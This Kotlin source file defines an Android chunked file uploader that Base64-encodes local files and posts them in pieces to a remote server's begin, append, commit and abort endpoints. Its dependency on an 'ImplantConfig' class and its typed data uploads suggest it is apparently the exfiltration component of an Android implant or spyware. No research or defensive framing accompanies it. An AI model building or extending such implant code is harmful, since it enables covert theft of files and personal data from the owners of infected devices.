package com.platform.client.net

import android.util.Base64
import com.platform.client.core.ImplantConfig
import kotlinx.serialization.json.*
import java.io.File

class ChunkedUploader(
    private val cfg: ImplantConfig,
    private val http: HttpClient,
) {
    val chunkSize = 1024 * 1024

    fun upload(file: File, dataType: String, compressed: Boolean = false): Boolean {
        val total = file.length().toInt()
        val begin = buildJsonObject {
            put("type", dataType)
            put("total_size", total)
            put("compressed", compressed)
        }.toString().toByteArray()

        val beginResp = http.post("chunk_begin", begin)
        if (!beginResp.isSuccessful) return false
        val sessionId = Json.parseToJsonElement(beginResp.body!!.string())
            .jsonObject["session_id"]!!.jsonPrimitive.content

        var seq = 0
        file.inputStream().use { input ->
            val buf = ByteArray(chunkSize)
            while (true) {
                val n = input.read(buf)
                if (n <= 0) break
                val payload = buildJsonObject {
                    put("session_id", sessionId)
                    put("seq", seq)
                    put("chunk", Base64.encodeToString(buf.copyOf(n), Base64.NO_WRAP))
                }.toString().toByteArray()
                val r = http.post("chunk_append", payload)
                if (!r.isSuccessful) { abort(sessionId); return false }
                r.close()
                seq++
            }
        }
        val commit = buildJsonObject { put("session_id", sessionId) }.toString().toByteArray()
        val commitResp = http.post("chunk_commit", commit)
        val ok = commitResp.isSuccessful
        commitResp.close()
        return ok
    }

    private fun abort(sessionId: String) {
        try {
            val payload = buildJsonObject { put("session_id", sessionId) }.toString().toByteArray()
            http.post("chunk_abort", payload).close()
        } catch (_: Exception) {}
    }
}
